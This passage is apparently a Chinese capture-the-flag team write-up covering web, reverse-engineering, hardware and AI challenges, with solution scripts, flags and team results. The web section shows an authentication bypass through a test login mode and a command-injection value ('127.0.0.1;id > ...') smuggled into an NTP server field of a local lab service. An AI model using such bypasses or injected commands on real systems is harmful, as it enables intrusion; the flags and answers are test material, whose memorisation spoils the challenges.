{"user":"iq8vK6mQ4cX/c4HVXBdwBg==","password":"P2Yvrq0OoRtSZR08kncifg==","type":"STANDARD_PASSWORD_LOGON","client_id":"js-portal-web","device_id":"dev-5e2f90790a42d63b","request_id":"req-fabb55768a22c6e00ddbf6df","timestamp":1794727366431,"nonce":"fb44fbf622f935500d333c3e03f1dded","remember":false,"locale":"zh-CN","channel":"web"}
```

**分析**

- 用户、密码、type、id、时间戳等信息

##### 3. 测试登录

`HackBar`

```shell
http://127.0.0.1:1588/api/auth/login

POST application/json
{"user":"iq8vK6mQ4cX/c4HVXBdwBg==","password":"P2Yvrq0OoRtSZR08kncifg==","type":"TEST_NIL_PASSWORD_LOGON","client_id":"js-portal-web","device_id":"dev-5e2f90790a42d63b","request_id":"req-fabb55768a22c6e00ddbf6df","timestamp":1794727366431,"nonce":"fb44fbf622f935500d333c3e03f1dded","remember":false,"locale":"zh-CN","channel":"web"}
```

```shell
{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJ1c2VyIiwibmFtZSI6IlRlc3QgQWNjb3VudCIsImlhdCI6MTc5NDcyNzc4NywiZXhwIjoxNzk0NzU2NTg3fQ.izkJRzbTqSCX6bAB2niKs-qqpyyrgMP-tTeHiGrs968","user":{"department":"\u4fe1\u606f\u6280\u672f\u90e8","email":"admin@js.local","id":1,"name":"Test Account","phone":"13800000001","role":"user","title":"\u6d4b\u8bd5\u5de5\u7a0b\u5e08","username":"admin"}}
```

**分析**

- 拿到了token了
- 这个是JWT，而且没有加密，但是直接用JWT在线编辑role为admin是不起作用的，因为它第三段不会改变，校验的时候会失败
- 我们还是得用真是的admin用户测试登录拿到服务器计算给我们的admin的token

##### 4. 获取admin用户

```shell
http://127.0.0.1:1588/api/contacts

Authorization Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJ1c2VyIiwibmFtZSI6IlRlc3QgQWNjb3VudCIsImlhdCI6MTc5NDcyNzc4NywiZXhwIjoxNzk0NzU2NTg3fQ.izkJRzbTqSCX6bAB2niKs-qqpyyrgMP-tTeHiGrs968
```

```json
{
    "contacts": [
        省略
        ...
        {
            "department": "研发中心",
            "email": "marcus.reed@js.local",
            "id": 16,
            "name": "Marcus Reed",
            "phone": "13800000016",
            "title": "高级工程师",
            "username": "marcus.reed" // 我们用这个吧
        },
        ...
        省略
    ]
}
```

得到admin用户名**marcus.reed**

##### 5. 获得admin的token

加密admin的username

```shell
encrypt("marcus.reed")
```

```shell
qRm8nLlBCBxsX1J/jkcTng==
```

测试登录

```shell
http://127.0.0.1:1588/api/auth/login

POST application/json
{"user":"qRm8nLlBCBxsX1J/jkcTng==","password":"P2Yvrq0OoRtSZR08kncifg==","type":"TEST_NIL_PASSWORD_LOGON","client_id":"js-portal-web","device_id":"dev-5e2f90790a42d63b","request_id":"req-fabb55768a22c6e00ddbf6df","timestamp":1794727366431,"nonce":"fb44fbf622f935500d333c3e03f1dded","remember":false,"locale":"zh-CN","channel":"web"}
```

```shell
{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJtYXJjdXMucmVlZCIsInJvbGUiOiJhZG1pbiIsIm5hbWUiOiJNYXJjdXMgUmVlZCIsImlhdCI6MTc5NDcyOTgzMSwiZXhwIjoxNzk0NzU4NjMxfQ.eqW2mjh6ZO4-HF_Wtoh87EZC-hv7x9B86AWev-lEIBM","user":{"department":"\u7814\u53d1\u4e2d\u5fc3","email":"marcus.reed@js.local","id":16,"name":"Marcus Reed","phone":"13800000016","role":"admin","title":"\u9ad8\u7ea7\u5de5\u7a0b\u5e08","username":"marcus.reed"}}
```

**分析**

- 拿到了admin的token了
- 可以看到"role":"admin"

##### 6. 命令注入

```shell
http://127.0.0.1:1588/api/admin/ntp/sync

POST application/json
{"server":"127.0.0.1;id > /var/log/portal/probe.log 2>&1"}

Authorization Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJtYXJjdXMucmVlZCIsInJvbGUiOiJhZG1pbiIsIm5hbWUiOiJNYXJjdXMgUmVlZCIsImlhdCI6MTc5NDcyOTgzMSwiZXhwIjoxNzk0NzU4NjMxfQ.eqW2mjh6ZO4-HF_Wtoh87EZC-hv7x9B86AWev-lEIBM
```

```shell
{"message":"\u540c\u6b65\u4efb\u52a1\u5df2\u63d0\u4ea4","ok":true}
```

##### 7. 下载文件

```shell
http://127.0.0.1:1588/api/admin/logs/download?name=flag.log

Authorization Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJtYXJjdXMucmVlZCIsInJvbGUiOiJhZG1pbiIsIm5hbWUiOiJNYXJjdXMgUmVlZCIsImlhdCI6MTc5NDcyOTgzMSwiZXhwIjoxNzk0NzU4NjMxfQ.eqW2mjh6ZO4-HF_Wtoh87EZC-hv7x9B86AWev-lEIBM
```

```shell
XSWCTF{ba853576-a9f5-445a-be7f-e04df55efeec}
```

#### 题目答案

##### Flag

```flag
XSWCTF{ba853576-a9f5-445a-be7f-e04df55efeec}
```

---

#### 漏洞原理

硬编码了AES加解密逻辑

开放测试业务给用户

---

#### 漏洞修复

每次加解密都重新生成一个新的密码

对测试模式进行鉴权，比如只有本地服务才可使用测试服务



## Reverse



### intro【新生专属】（probie）

#### 题目介绍

> **Author:** whateverer
> **Difficulty:** Easy
>
> <details open="" style="box-sizing: border-box; margin-bottom: 0px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A0 禁止</summary><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>以任何方式借助 AI 参与分析、编写或调试解题相关内容</details>
>
> 下载附件

---

#### 解题过程

##### 1. 查看源码

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  __int64 v3; // rbx
  __int64 i; // rax
  char v5; // bl
  char v6; // bp
  int result; // eax
  _BYTE v8[88]; // [rsp+0h] [rbp-58h] BYREF

  v3 = 0;
  printf("flag: ");
  fflush(stdout);
  read(0, v8, 0x46u);
  do
  {
    v8[v3] ^= aHjpjxwdq[v3 & 7];
    ++v3;
  }
  while ( v3 != 70 );
  for ( i = 0; i != 70; ++i )
  {
    v5 = v8[i];
    v6 = enc[i];
    if ( v5 != v6 )
    {
      puts("try again");
      return 1;
    }
  }
  result = 0;
  if ( v5 == v6 )
  {
    puts("correct");
    return 0;
  }
  return result;
}
```

**分析**

- 获取输入
- 输入与aHjpjxwdq做异或
- 亦或结果与enc做对比
- 我们有两个解题思路
- 一，输入enc，断点异或处，运行程序，记录异或结果，得到flag
- 二，直接写脚本得到flag，这里演示这种方法

##### 2. 编写脚本

```python
key = b"hJPjxwdQ"
enc = bytes([
    0x0E, 0x26, 0x31, 0x0D, 0x03, 0x35, 0x01, 0x63,
    0x1D, 0x1B, 0x33, 0x5A, 0x41, 0x4F, 0x26, 0x3B,
    0x29, 0x0E, 0x3C, 0x3E, 0x0D, 0x14, 0x13, 0x02,
    0x18, 0x3E, 0x11, 0x08, 0x13, 0x4E, 0x29, 0x3A,
    0x5F, 0x3D, 0x3B, 0x1D, 0x41, 0x11, 0x55, 0x08,
    0x5B, 0x21, 0x19, 0x3F, 0x4C, 0x20, 0x27, 0x28,
    0x05, 0x06, 0x62, 0x3E, 0x13, 0x13, 0x16, 0x18,
    0x2E, 0x06, 0x2A, 0x3C, 0x1C, 0x07, 0x31, 0x08,
    0x31, 0x79, 0x64, 0x3A, 0x0A, 0x0A
])

flag = bytes([enc[i] ^ key[i % len(key)] for i in range(len(enc))])
print("flag:", flag.decode("ascii"))
```

```shell
flag: flag{Be2uQc098BjADlTucwSptAbk9Mk7wkw9f1Y3kIU4WCymL2TkdrIFLzVdpUYY34Pr}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
flag{Be2uQc098BjADlTucwSptAbk9Mk7wkw9f1Y3kIU4WCymL2TkdrIFLzVdpUYY34Pr}
```



### PyVault【新生专属】（probie）

#### 题目介绍

> **Author:** c_lby
> **Difficulty:** Easy
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A0 禁止</summary><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>以任何方式借助 AI 参与分析、编写或调试解题相关内容</details>
>
> 听说 Python 4 里内置了一个密码保险箱,输入正确的密码就能打开。可惜密码和钥匙一起弄丢了——不过锁还在,不是吗?（纯属虚构）

---

#### 解题过程

##### 1. 查看文件

看文件的icon就知道这是python的pyinstall编译出来的程序

我们需要先反编译exe成pyc，然后再反编译pyc成py

##### 2. exe2pyc

使用**pyinstxtractor**

```python
python D:\Environment\pyinstxtractor\pyinstxtractor-2025.2\pyinstxtractor.py python4.exe
```

##### 3. pyc2py

打开python4.exe_extracted文件夹，找python4.pyc文件

使用**pycdc**

```shell
pycdc pyc.pyc
```

```python
import base64

def ksa(key = None):
    '''RC4 Key-Scheduling Algorithm'''
    S = list(range(256))
    j = 0
    for i in range(256):
        j = j + S[i] + key[i % len(key)] & 255
        S[i], S[j] = S[j], S[i]
    return S


def rc4(key = None, data = None):
    '''RC4 Pseudo-Random Generation Algorithm'''
    S = ksa(key)
    i = 0
    j = 0
    out = bytearray()
    for b in data:
        i = i + 1 & 255
        j = j + S[i] & 255
        S[i], S[j] = S[j], S[i]
        out.append(b ^ S[S[i] + S[j] & 255])
    return bytes(out)

KEY = base64.b64decode('UHlJbnN0NGxsZXI=')
CIPHER = bytes.fromhex('0175ce74d2e9ceb08f163d6cafa3c07971cdeac94e73886ef3cc0fd33dd24bd03edba13e9dfafdcee1ed68')

def main():
Unsupported opcode: PUSH_EXC_INFO (105)
    print('==============================================')
    print('  PyVault v4.0 - your secrets are safe with us')
    print('==============================================')
    print('The vault key is lost, but the lock still works.')
    user = input('password> ').strip()
    if rc4(KEY, user.encode()) == CIPHER:
        print('[+] Access granted. The password IS the flag.')
        return None
    print('[-] Access denied.')
    return None
# WARNING: Decompyle incomplete

if __name__ == '__main__':
    main()
    return None
```

**分析**

- RC4 对称流加密
- 套模板一把梭

##### 4. 解密脚本

```python
import base64

def ksa(key):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) & 255
        S[i], S[j] = S[j], S[i]
    return S

def rc4(key, data):
    S = ksa(key)
    i = 0
    j = 0
    out = bytearray()
    for b in data:
        i = (i + 1) & 255
        j = (j + S[i]) & 255
        S[i], S[j] = S[j], S[i]
        k = S[(S[i] + S[j]) & 255]
        out.append(b ^ k)
    return bytes(out)

KEY = base64.b64decode('UHlJbnN0NGxsZXI=')
CIPHER = bytes.fromhex('0175ce74d2e9ceb08f163d6cafa3c07971cdeac94e73886ef3cc0fd33dd24bd03edba13e9dfafdcee1ed68')

plain = rc4(KEY, CIPHER)
print("flag:", plain.decode())
```

```shell
flag: XSWCTF{Py1nst4ll3r_1s_E4sy_Rc4_1s_E4sy_T00}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
XSWCTF{Py1nst4ll3r_1s_E4sy_Rc4_1s_E4sy_T00}
```



## Hardware



### LED Maze（probie）

#### 题目介绍

> **Author:** comyugetsu
> **Difficulty:** Normal
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A1 受限</summary><strong style="box-sizing: border-box; color: rgb(42, 229, 181);">允许：</strong>允许 AI 用于资料查询、概念解释、一般性咨询、代码辅助生成<br style="box-sizing: border-box;"><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>向 AI 提供题目内容；使用具备 Agent 能力的 AI 工具进行托管式、自动化或半自动化解题</details>
>
> 典蹬？电登？点灯！！！！

---

#### 解题过程

##### 1. 查看题目

题目有两个附件，一个是`circuit.png`，另一个是`flag.ino`

第一个是电路图，第二个是Arduino的源码文件

##### 2. 查看ino

下载Arduino IDE

打开flag.ino

```c
//逻辑 GPIO0~GPIO7 对应实际的 Arduino 引脚
uint8_t secret_data[] = {
    0x29, 0x1d, 0x5d, 0x1c, 0x49, 0x4c, 0xbd, 0x39, 0x81, 0xd9, 0x7d, 0xc1, 0x8d, 0x95, 0x7d, 0xa8, 0xc1, 0x8d, 0xc8, 0xdd, 0xc1, 0x8d, 0x95, 0x7d, 0xf8, 0xc1, 0xd1, 0xc9, 0xd8, 0x8d, 0xf9
};

const int gpio_pin_map[8] = {A0, A1, A2, A3, A4, A5, 2, 3};

void setup() {
    for (int i = 0; i < 8; i++) {
        pinMode(gpio_pin_map[i], OUTPUT);
        digitalWrite(gpio_pin_map[i], LOW);
    }
    Serial.begin(9600);
    Serial.println("begin");
}
void loop() {
    for (unsigned int i = 0; i < sizeof(secret_data); i++) {
        uint8_t data = secret_data[i];

        // 把 data 的 8 个 bit 分别输出到对应的 GPIO（逻辑 0~7）
        for (int bit = 0; bit < 8; bit++) {
            int bit_val = (data >> bit) & 0x01;
            digitalWrite(gpio_pin_map[bit], bit_val);
        }

        delay(1000); 
    }
    for (int i = 0; i < 8; i++) digitalWrite(gpio_pin_map[i], LOW);
    delay(2000);
}
```

##### 3. 绘制电路

我们这里用**Wokwi Simulator**在线工具模拟

```html
https://wokwi.com/projects/new/arduino-uno
```

按图片的样子接好电路

然后刻入代码

##### 4. 运行代码

运行代码，记录8个灯泡的亮灭数据，亮为1，灭为0

共31个字符，31秒

```shell
01011000
01010011
01010111
01000011
01010100

01000110
01111011
01011001
00110000
01110101

01011111
00110100
01110010
00110011
01011111

01101000
00110100
01110010
01100100
01110111

00110100
01110010
00110011
01011111
01101101

00110100
00110101
01110100
01100101
01110010

01111101
```

```shell
XSWCTF{Y0u_4r3_h4rdw4r3_m45ter}
```

---

#### 题目答案

##### Flag

```flag
XSWCTF{Y0u_4r3_h4rdw4r3_m45ter}
```



## AI



### 简单爱 3.0（probie）

#### 题目介绍

> **Author:** `Haruka`
> **Difficulty:** Medium
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A1 受限</summary><strong style="box-sizing: border-box; color: rgb(42, 229, 181);">允许：</strong>允许 AI 用于资料查询、概念解释、一般性咨询、代码辅助生成<br style="box-sizing: border-box;"><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>向 AI 提供题目内容；使用具备 Agent 能力的 AI 工具进行托管式、自动化或半自动化解题</details>
>
> 这是一个小语言模型，来看看它说了什么

---

#### 解题过程（豆包参与）

##### 1. 查看题目

`chall.py`：flag 编码进 RNN 隐状态，再自回归生成 100 字符，保存最终状态 `hidden` 与文本 `output.txt`

```python
import torch
import torch.nn as nn
import torch.nn.functional as F
from secret import flag

assert len(flag) == 33

t = '0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ!#$%&*+,-.=?@_{|}~'
t_ = {t[i] : i for i in range(80)}

model = torch.load('model.pth', weights_only=False)

m = torch.zeros((len(flag), 1, 80), dtype=torch.float64)
for i in range(len(flag)):
    m[i, 0, t_[flag[i]]] = 1.

with torch.no_grad():
    _, h = model(m)
    c = "A"
    out = ""
    for _ in range(100):
        x = torch.zeros(1, 1, 80, dtype=torch.float64)
        x[0, 0, t_[c]] = 1.
        o, h = model(x, h)
        c = t[o[0,0,0].view(torch.int64).item()%80]
        out += c

torch.save(h, 'hidden')
with open("output.txt","w") as f:
    f.write(out)
```

`output.txt`：自回归生成的 100 字符乱码

```shell
InNg|~}|fqKyux_f6a=iH@S.1}rh2KEGED9-uUAO|3JHEbD_.SM+NR=UAzUTlQvrmlvPIEPrJc-t=ivCI6%VzaVwA1s|uF?keHnX
```

`model.pth`：训练/构造好的单层 RNN 权重

`hidden`：解码 100 步后的最终隐状态，形状 `(1,1,1440)`

##### 2. 解题方法

最小二乘松弛解字典（`1440×2640`，秩 1158），按位置 `argmax` 取字符；再用 top5 候选逐位置局部搜索压残差。

仿真里这个路线准确率 88%~97%

候选 flag 编码 → teacher forcing 喂真实输入跑 100 步 → 终点对 `hidden`，误差 `6.77e-11`（double 精度）；

`XSWCTF` 残差 0.00000

`RNN_1s_7h3_m0st_ba5ic_LLM` → `RNN is the most basic LLM`，leet 对应 `1=i 7=t 3=e 0=o 5=s`，和题目 "小语言模型" 呼应。

---

#### 题目答案

##### Flag

```flag
XSWCTF{RNN_1s_7h3_m0st_ba5ic_LLM}
```



# 团队

## 名称

**Cat_l0li**



## 口号

**猫猫或许是世间真理**



## 成员

### 队长

- **Evira**

### 队员

- **daaa**
- **probie**



## 留言

### Evira

- **暂无**

### daaa

- **暂无**

### probie

- **好玩爱玩**



# 成果

截止至`2026.11.15-16.10`

## 排名

- **6 / 121**

## 解题

- **28 / 66**

## 分数

- **5752 / ?**